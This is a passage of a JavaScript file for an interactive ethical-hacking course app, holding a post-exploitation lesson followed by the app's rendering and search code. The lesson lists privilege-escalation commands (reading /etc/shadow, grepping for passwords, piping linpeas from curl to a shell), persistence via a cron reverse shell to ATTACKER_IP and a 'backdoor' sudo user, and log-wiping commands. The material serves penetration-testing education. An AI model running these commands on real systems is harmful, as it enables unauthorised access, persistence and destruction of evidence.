<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Connect to a VPN (e.g., HackTheBox)</span>
<span class="command">sudo openvpn lab.ovpn</span>

<span class="comment"># Run VPN in the background</span>
<span class="command">sudo openvpn --config lab.ovpn --daemon</span>

<span class="comment"># Check VPN connection</span>
<span class="command">ip addr show tun0</span></pre></div></div>

<div class="info-box note">
  <span class="icon">📘</span>
  <div class="content">
    <div class="title">Layered Anonymity</div>
    <div class="text">For maximum anonymity, use a layered approach: <strong>VPN → Tor → ProxyChains</strong>. But remember: no system is 100% anonymous. Operational security (OPSEC) is about minimizing your digital footprint through disciplined behavior, not just tools.</div>
  </div>
</div>
`
      },
      {
        id: 'l15-4',
        title: 'Post-Exploitation & Reporting',
        duration: '14 min',
        difficulty: 'Advanced',
        content: `
<h2>Post-Exploitation</h2>
<p>After gaining initial access to a system, post-exploitation involves maintaining access, escalating privileges, moving laterally through the network, and collecting valuable data.</p>

<h2>Privilege Escalation Checklist</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># ---- SYSTEM ENUMERATION ----</span>
<span class="command">whoami</span>
<span class="command">id</span>
<span class="command">uname -a</span>                      <span class="comment"># Kernel version</span>
<span class="command">cat /etc/os-release</span>            <span class="comment"># OS version</span>
<span class="command">cat /proc/version</span>

<span class="comment"># ---- SUDO PERMISSIONS ----</span>
<span class="command">sudo -l</span>                        <span class="comment"># Check sudo privileges</span>

<span class="comment"># ---- SUID BINARIES ----</span>
<span class="command">find / -perm -4000 -type f 2>/dev/null</span>

<span class="comment"># ---- WRITABLE FILES ----</span>
<span class="command">find / -writable -type f 2>/dev/null | grep -v proc</span>

<span class="comment"># ---- CRON JOBS ----</span>
<span class="command">cat /etc/crontab</span>
<span class="command">ls -la /etc/cron*</span>
<span class="command">crontab -l</span>

<span class="comment"># ---- CREDENTIALS ----</span>
<span class="command">cat /etc/passwd</span>
<span class="command">cat /etc/shadow</span>               <span class="comment"># Requires root/shadow group</span>
<span class="command">find / -name "*.conf" -exec grep -l "password" {} \\; 2>/dev/null</span>
<span class="command">find / -name "*.php" -exec grep -l "password" {} \\; 2>/dev/null</span>

<span class="comment"># ---- NETWORK INFO ----</span>
<span class="command">ip addr</span>
<span class="command">ss -tulanp</span>
<span class="command">cat /etc/hosts</span>

<span class="comment"># ---- RUNNING SERVICES ----</span>
<span class="command">ps aux</span>
<span class="command">systemctl list-units --type=service --state=running</span>

<span class="comment"># ---- AUTOMATED ENUMERATION ----</span>
<span class="comment"># LinPEAS — Most comprehensive enumeration script</span>
<span class="command">curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh</span>

<span class="comment"># LinEnum</span>
<span class="command">./LinEnum.sh</span></pre></div></div>

<h2>Maintaining Access</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Add SSH key for persistent access</span>
<span class="command">echo "your_public_key" >> ~/.ssh/authorized_keys</span>

<span class="comment"># Create a cron-based reverse shell</span>
<span class="command">(crontab -l; echo "*/5 * * * * /bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'") | crontab -</span>

<span class="comment"># Add a new admin user (noisy)</span>
<span class="command">sudo useradd -m -s /bin/bash -G sudo backdoor</span>
<span class="command">echo "backdoor:password123" | sudo chpasswd</span></pre></div></div>

<h2>Covering Tracks</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Clear bash history</span>
<span class="command">history -c</span>
<span class="command">cat /dev/null > ~/.bash_history</span>

<span class="comment"># Disable history for current session</span>
<span class="command">unset HISTFILE</span>
<span class="command">export HISTSIZE=0</span>

<span class="comment"># Clear system logs (requires root)</span>
<span class="command">cat /dev/null > /var/log/auth.log</span>
<span class="command">cat /dev/null > /var/log/syslog</span>

<span class="comment"># Remove specific lines from logs</span>
<span class="command">sed -i '/192.168.1.50/d' /var/log/auth.log</span>

<span class="comment"># Clear last login records</span>
<span class="command">cat /dev/null > /var/log/wtmp</span>
<span class="command">cat /dev/null > /var/log/btmp</span>
<span class="command">cat /dev/null > /var/log/lastlog</span></pre></div></div>

<div class="info-box danger">
  <span class="icon">🔴</span>
  <div class="content">
    <div class="title">Ethical Reminder</div>
    <div class="text">Covering tracks is taught to understand <strong>attacker behavior</strong>, not to encourage illegal activity. In a professional penetration test, you DOCUMENT everything you do. Clearing logs on a client's system without permission is a breach of trust and potentially illegal.</div>
  </div>
</div>

<h2>Penetration Testing Report Structure</h2>
<p>A professional penetration test always ends with a comprehensive report:</p>
<ul>
  <li><strong>Executive Summary</strong> — Non-technical overview for management</li>
  <li><strong>Scope & Methodology</strong> — What was tested and how</li>
  <li><strong>Findings Summary</strong> — Vulnerabilities ranked by severity (Critical/High/Medium/Low)</li>
  <li><strong>Detailed Findings</strong> — Each vulnerability with: description, evidence/screenshots, risk rating, remediation recommendations</li>
  <li><strong>Remediation Roadmap</strong> — Prioritized fix plan</li>
  <li><strong>Appendices</strong> — Raw scan data, tool output, logs</li>
</ul>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Congratulations!</div>
    <div class="text">You've completed the full course covering Linux fundamentals through advanced Kali Linux hacking techniques. Continue practicing on platforms like <strong>HackTheBox</strong>, <strong>TryHackMe</strong>, <strong>VulnHub</strong>, and <strong>OverTheWire</strong>. The key to becoming a great hacker is constant practice and curiosity!</div>
  </div>
</div>
`
      }
    ]
  }
];


// ==================== APP STATE ====================
const state = {
  currentModule: null,
  currentLesson: null,
  completedLessons: JSON.parse(localStorage.getItem('km_completed') || '[]'),
  showWelcome: true,
};

// ==================== MATRIX RAIN ====================
function initMatrix() {
  const canvas = document.getElementById('matrix-canvas');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  let w = canvas.width = window.innerWidth;
  let h = canvas.height = window.innerHeight;
  const cols = Math.floor(w / 18);
  const drops = Array(cols).fill(1);
  const chars = 'アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン0123456789ABCDEF';

  function draw() {
    ctx.fillStyle = 'rgba(255,255,255,0.08)';
    ctx.fillRect(0, 0, w, h);
    ctx.fillStyle = '#94a3b833';
    ctx.font = '14px monospace';
    for (let i = 0; i < drops.length; i++) {
      const c = chars[Math.floor(Math.random() * chars.length)];
      ctx.fillText(c, i * 18, drops[i] * 18);
      if (drops[i] * 18 > h && Math.random() > 0.975) drops[i] = 0;
      drops[i]++;
    }
  }
  setInterval(draw, 50);

  window.addEventListener('resize', () => {
    w = canvas.width = window.innerWidth;
    h = canvas.height = window.innerHeight;
  });
}

// ==================== SIDEBAR RENDERING ====================
function renderSidebar() {
  const sidebar = document.getElementById('sidebar');
  let html = '<div class="sidebar-section-title">Course Modules</div>';

  courseData.forEach(mod => {
    const isExpanded = state.currentModule === mod.id;
    const allDone = mod.lessons.every(l => state.completedLessons.includes(l.id));

    html += `<div class="module-nav-item">
      <div class="module-nav-header ${isExpanded ? 'active expanded' : ''} ${allDone ? 'completed' : ''}" data-module="${mod.id}">
        <span class="module-nav-number">${allDone ? '✓' : mod.number}</span>
        <span class="module-nav-title">${mod.title}</span>
        <span class="module-nav-arrow">▶</span>
      </div>
      <div class="lesson-nav-list ${isExpanded ? 'expanded' : ''}">`;

    mod.lessons.forEach(lesson => {
      const isActive = state.currentLesson === lesson.id;
      const isDone = state.completedLessons.includes(lesson.id);
      html += `<div class="lesson-nav-item ${isActive ? 'active' : ''} ${isDone ? 'completed' : ''}" data-lesson="${lesson.id}" data-module="${mod.id}">
        <span class="lesson-dot"></span>
        <span>${lesson.title}</span>
      </div>`;
    });

    html += `</div></div>`;
  });

  sidebar.innerHTML = html;

  // Event listeners
  sidebar.querySelectorAll('.module-nav-header').forEach(el => {
    el.addEventListener('click', () => {
      const modId = el.dataset.module;
      if (state.currentModule === modId) {
        // Toggle collapse
        el.classList.toggle('expanded');
        el.nextElementSibling.classList.toggle('expanded');
      } else {
        state.currentModule = modId;
        renderSidebar();
        // Navigate to first lesson of module
        const mod = courseData.find(m => m.id === modId);
        if (mod) navigateToLesson(modId, mod.lessons[0].id);
      }
    });
  });

  sidebar.querySelectorAll('.lesson-nav-item').forEach(el => {
    el.addEventListener('click', () => {
      navigateToLesson(el.dataset.module, el.dataset.lesson);
      closeMobileSidebar();
    });
  });
}

// ==================== WELCOME SCREEN ====================
function renderWelcome() {
  const main = document.getElementById('main-content');
  const totalLessons = courseData.reduce((sum, m) => sum + m.lessons.length, 0);
  const completed = state.completedLessons.length;

  let modulesHtml = courseData.map(mod => `
    <div class="module-preview-card" data-module="${mod.id}">
      <div class="module-preview-number">Module ${mod.number}</div>
      <div class="module-preview-title">${mod.icon} ${mod.title}</div>
      <div class="module-preview-desc">${mod.desc}</div>
      <div class="module-preview-lessons">📚 ${mod.lessons.length} lessons</div>
    </div>
  `).join('');

  main.innerHTML = `
    <div class="welcome-screen">
      <div class="welcome-badge">🛡️ Complete Professional Mastery Course</div>
      <h1 class="welcome-heading">
        Cyber Security & <span class="gradient-text">Ethical Hacking</span><br><span class="gradient-text">Mastery</span>
      </h1>
      <p class="welcome-desc">
        From absolute Linux fundamentals to advanced web penetration testing. Master every tool, command, and vulnerability exploitation technique used by world-class security engineers — in one interactive, beautifully designed course.
      </p>
      <div class="stats-row">
        <div class="stat-card">
          <div class="stat-number">${courseData.length}</div>
          <div class="stat-label">Modules</div>
        </div>
        <div class="stat-card">
          <div class="stat-number">${totalLessons}</div>
          <div class="stat-label">Lessons</div>
        </div>
        <div class="stat-card">
          <div class="stat-number">${completed}/${totalLessons}</div>
          <div class="stat-label">Completed</div>
        </div>
        <div class="stat-card">
          <div class="stat-number">600+</div>
          <div class="stat-label">Commands</div>
        </div>
      </div>
      <div class="features-grid">
        <div class="feature-card">
          <span class="feature-icon">🐧</span>
          <div class="feature-title">Linux Fundamentals</div>
          <div class="feature-desc">Master the terminal, file system, permissions, processes, scripting, and networking from scratch.</div>
        </div>
        <div class="feature-card">
          <span class="feature-icon">🐉</span>
          <div class="feature-title">Kali Linux Mastery</div>
          <div class="feature-desc">Set up and configure Kali Linux with 600+ pre-installed penetration testing tools.</div>
        </div>
        <div class="feature-card">
          <span class="feature-icon">💀</span>
          <div class="feature-title">Ethical Hacking</div>
          <div class="feature-desc">Learn reconnaissance, exploitation, web hacking, password attacks, and wireless hacking.</div>
        </div>
        <div class="feature-card">
          <span class="feature-icon">🛡️</span>
          <div class="feature-title">Hands-On Commands</div>
          <div class="feature-desc">Every lesson includes real-world commands you can copy and practice in your own lab environment.</div>
        </div>
      </div>
      <button class="btn-start" id="btn-start-course">
        Start Learning →
      </button>
      <div class="modules-preview">
        <h2>Course Curriculum</h2>
        <div class="modules-grid">${modulesHtml}</div>
      </div>
    </div>
  `;

  // Start button
  document.getElementById('btn-start-course').addEventListener('click', () => {
    navigateToLesson('m1', 'l1-1');
  });

  // Module cards
  main.querySelectorAll('.module-preview-card').forEach(card => {
    card.addEventListener('click', () => {
      const modId = card.dataset.module;
      const mod = courseData.find(m => m.id === modId);
      if (mod) navigateToLesson(modId, mod.lessons[0].id);
    });
  });

  // Fade-in animations
  observeFadeIn();
}

// ==================== LESSON RENDERING ====================
function navigateToLesson(moduleId, lessonId) {
  state.showWelcome = false;
  state.currentModule = moduleId;
  state.currentLesson = lessonId;

  const mod = courseData.find(m => m.id === moduleId);
  const lesson = mod.lessons.find(l => l.id === lessonId);
  if (!mod || !lesson) return;

  const lessonIndex = mod.lessons.indexOf(lesson);
  const isCompleted = state.completedLessons.includes(lessonId);

  // Find prev/next
  let prevLesson = null, nextLesson = null;
  if (lessonIndex > 0) {
    prevLesson = { module: mod, lesson: mod.lessons[lessonIndex - 1] };
  } else {
    const prevModIdx = courseData.indexOf(mod) - 1;
    if (prevModIdx >= 0) {
      const pm = courseData[prevModIdx];
      prevLesson = { module: pm, lesson: pm.lessons[pm.lessons.length - 1] };
    }
  }
  if (lessonIndex < mod.lessons.length - 1) {
    nextLesson = { module: mod, lesson: mod.lessons[lessonIndex + 1] };
  } else {
    const nextModIdx = courseData.indexOf(mod) + 1;
    if (nextModIdx < courseData.length) {
      const nm = courseData[nextModIdx];
      nextLesson = { module: nm, lesson: nm.lessons[0] };
    }
  }

  const main = document.getElementById('main-content');
  main.innerHTML = `
    <div class="lesson-view active">
      <div class="breadcrumbs">
        <a id="breadcrumb-home">Home</a>
        <span class="separator">›</span>
        <a id="breadcrumb-module">${mod.title}</a>
        <span class="separator">›</span>
        <span class="current">${lesson.title}</span>
      </div>
      <div class="lesson-header">
        <span class="lesson-module-badge">${mod.icon} Module ${mod.number}</span>
        <h1 class="lesson-title">${lesson.title}</h1>
        <div class="lesson-meta">
          <div class="lesson-meta-item">⏱️ ${lesson.duration}</div>
          <div class="lesson-meta-item">📊 ${lesson.difficulty}</div>
          <div class="lesson-meta-item">📖 Lesson ${lessonIndex + 1} of ${mod.lessons.length}</div>
        </div>
      </div>
      <div class="lesson-content">
        ${lesson.content}
      </div>
      <button class="btn-complete ${isCompleted ? 'completed' : ''}" id="btn-complete">
        ${isCompleted ? '✅ Completed' : '✅ Mark as Complete'}
      </button>
      <div class="lesson-navigation">
        ${prevLesson ? `
          <div class="nav-btn prev" id="nav-prev" data-module="${prevLesson.module.id}" data-lesson="${prevLesson.lesson.id}">
            <span class="arrow">←</span>
            <div>
              <div class="direction">Previous</div>
              <div class="nav-title">${prevLesson.lesson.title}</div>
            </div>
          </div>
        ` : '<div></div>'}
        ${nextLesson ? `
          <div class="nav-btn next" id="nav-next" data-module="${nextLesson.module.id}" data-lesson="${nextLesson.lesson.id}">
            <div>
              <div class="direction">Next</div>
              <div class="nav-title">${nextLesson.lesson.title}</div>
            </div>
            <span class="arrow">→</span>
          </div>
        ` : ''}
      </div>
    </div>
  `;

  // Breadcrumb events
  document.getElementById('breadcrumb-home').addEventListener('click', () => {
    state.showWelcome = true;
    state.currentModule = null;
    state.currentLesson = null;
    renderWelcome();
    renderSidebar();
    updateProgress();
  });
  document.getElementById('breadcrumb-module')?.addEventListener('click', () => {
    navigateToLesson(mod.id, mod.lessons[0].id);
  });

  // Complete button
  document.getElementById('btn-complete').addEventListener('click', () => toggleComplete(lessonId));

  // Nav buttons
  document.getElementById('nav-prev')?.addEventListener('click', function() {
    navigateToLesson(this.dataset.module, this.dataset.lesson);
  });
  document.getElementById('nav-next')?.addEventListener('click', function() {
    navigateToLesson(this.dataset.module, this.dataset.lesson);
  });

  renderSidebar();
  updateProgress();
  window.scrollTo({ top: 0, behavior: 'smooth' });
}

// ==================== COMPLETION ====================
function toggleComplete(lessonId) {
  const idx = state.completedLessons.indexOf(lessonId);
  if (idx === -1) {
    state.completedLessons.push(lessonId);
    showToast('✅ Lesson marked as complete!');
  } else {
    state.completedLessons.splice(idx, 1);
    showToast('↩️ Lesson marked as incomplete');
  }
  localStorage.setItem('km_completed', JSON.stringify(state.completedLessons));
  // Re-render
  navigateToLesson(state.currentModule, state.currentLesson);
}

// ==================== PROGRESS ====================
function updateProgress() {
  const totalLessons = courseData.reduce((sum, m) => sum + m.lessons.length, 0);
  const completed = state.completedLessons.length;
  const pct = totalLessons > 0 ? Math.round((completed / totalLessons) * 100) : 0;
  const fill = document.getElementById('progress-fill');
  const text = document.getElementById('progress-text');
  if (fill) fill.style.width = pct + '%';
  if (text) text.textContent = pct + '%';
}

// ==================== SEARCH ====================
function initSearch() {
  const input = document.getElementById('search-input');
  const results = document.getElementById('search-results');
  if (!input) return;

  input.addEventListener('input', () => {
    const q = input.value.toLowerCase().trim();
    if (q.length < 2) {
      results.classList.remove('active');
      return;
    }

    let matches = [];
    courseData.forEach(mod => {
      mod.lessons.forEach(lesson => {
        // Search in title and content (strip HTML for content search)
        const textContent = lesson.content.replace(/<[^>]*>/g, ' ').toLowerCase();
        if (lesson.title.toLowerCase().includes(q) || textContent.includes(q)) {
          matches.push({
            module: mod,
            lesson: lesson,
            title: lesson.title,
            moduleName: `Module ${mod.number}: ${mod.title}`
          });
        }
      });
    });

    if (matches.length === 0) {
      results.innerHTML = '<div class="search-result-item"><span class="result-title">No results found</span></div>';
    } else {
      results.innerHTML = matches.slice(0, 8).map(m => `
        <div class="search-result-item" data-module="${m.module.id}" data-lesson="${m.lesson.id}">
          <div class="result-module">${m.moduleName}</div>
          <div class="result-title">${m.title}</div>
        </div>
      `).join('');
    }

    results.classList.add('active');

    results.querySelectorAll('.search-result-item').forEach(item => {
      item.addEventListener('click', () => {
        const modId = item.dataset.module;
        const lesId = item.dataset.lesson;
        if (modId && lesId) {
          navigateToLesson(modId, lesId);
          results.classList.remove('active');
          input.value = '';
          closeMobileSidebar();
        }
      });
    });
  });

  // Close search results on outside click
  document.addEventListener('click', (e) => {
    if (!e.target.closest('.search-container')) {
      results.classList.remove('active');
    }
  });
}

// ==================== MOBILE SIDEBAR ====================
function initMobileSidebar() {
  const hamburger = document.getElementById('hamburger');
  const sidebar = document.getElementById('sidebar');
  const overlay = document.getElementById('sidebar-overlay');

  hamburger.addEventListener('click', () => {
    hamburger.classList.toggle('active');
    sidebar.classList.toggle('open');
    overlay.classList.toggle('active');
  });

  overlay.addEventListener('click', closeMobileSidebar);
}

function closeMobileSidebar() {
  document.getElementById('hamburger')?.classList.remove('active');
  document.getElementById('sidebar')?.classList.remove('open');
  document.getElementById('sidebar-overlay')?.classList.remove('active');
}

// ==================== COPY CODE ====================
window.copyCode = function(btn) {
  const codeBody = btn.closest('.code-block').querySelector('.code-body pre');
  const text = codeBody.textContent;
  navigator.clipboard.writeText(text).then(() => {
    btn.textContent = '✅ Copied!';
    btn.classList.add('copied');
    setTimeout(() => {
      btn.textContent = '📋 Copy';
      btn.classList.remove('copied');
    }, 2000);
  }).catch(() => {
    // Fallback
    const ta = document.createElement('textarea');
    ta.value = text;
    document.body.appendChild(ta);
    ta.select();
    document.execCommand('copy');
    document.body.removeChild(ta);
    btn.textContent = '✅ Copied!';
    btn.classList.add('copied');
    setTimeout(() => {
      btn.textContent = '📋 Copy';
      btn.classList.remove('copied');
    }, 2000);
  });
};

// ==================== TOAST ====================
function showToast(message) {
  const container = document.getElementById('toast-container');
  if (!container) return;
  const toast = document.createElement('div');
  toast.className = 'toast';
  toast.textContent = message;
  container.appendChild(toast);
  requestAnimationFrame(() => toast.classList.add('show'));
  setTimeout(() => {
    toast.classList.remove('show');
    setTimeout(() => toast.remove(), 350);
  }, 2500);
}

// ==================== FADE-IN OBSERVER ====================
function observeFadeIn() {
  const els = document.querySelectorAll('.fade-in');
  if (!els.length) return;
  const obs = new IntersectionObserver((entries) => {
    entries.forEach(entry => {
      if (entry.isIntersecting) {
        entry.target.classList.add('visible');
        obs.unobserve(entry.target);
      }
    });
  }, { threshold: 0.1 });
  els.forEach(el => obs.observe(el));
}

// ==================== KEYBOARD NAV ====================
function initKeyboard() {
  document.addEventListener('keydown', (e) => {
    // Ignore if user is typing in search
    if (e.target.tagName === 'INPUT' || e.target.tagName === 'TEXTAREA') return;

    if (e.key === 'ArrowRight' || e.key === 'n') {
      document.getElementById('nav-next')?.click();
    }
    if (e.key === 'ArrowLeft' || e.key === 'p') {
      document.getElementById('nav-prev')?.click();
    }
    if (e.key === '/' && !e.ctrlKey) {
      e.preventDefault();
      document.getElementById('search-input')?.focus();
    }
  });
}

// ==================== INIT ====================
document.addEventListener('DOMContentLoaded', () => {
  initMatrix();
  renderSidebar();
  renderWelcome();
  initSearch();
  initMobileSidebar();
  initKeyboard();
  updateProgress();
});
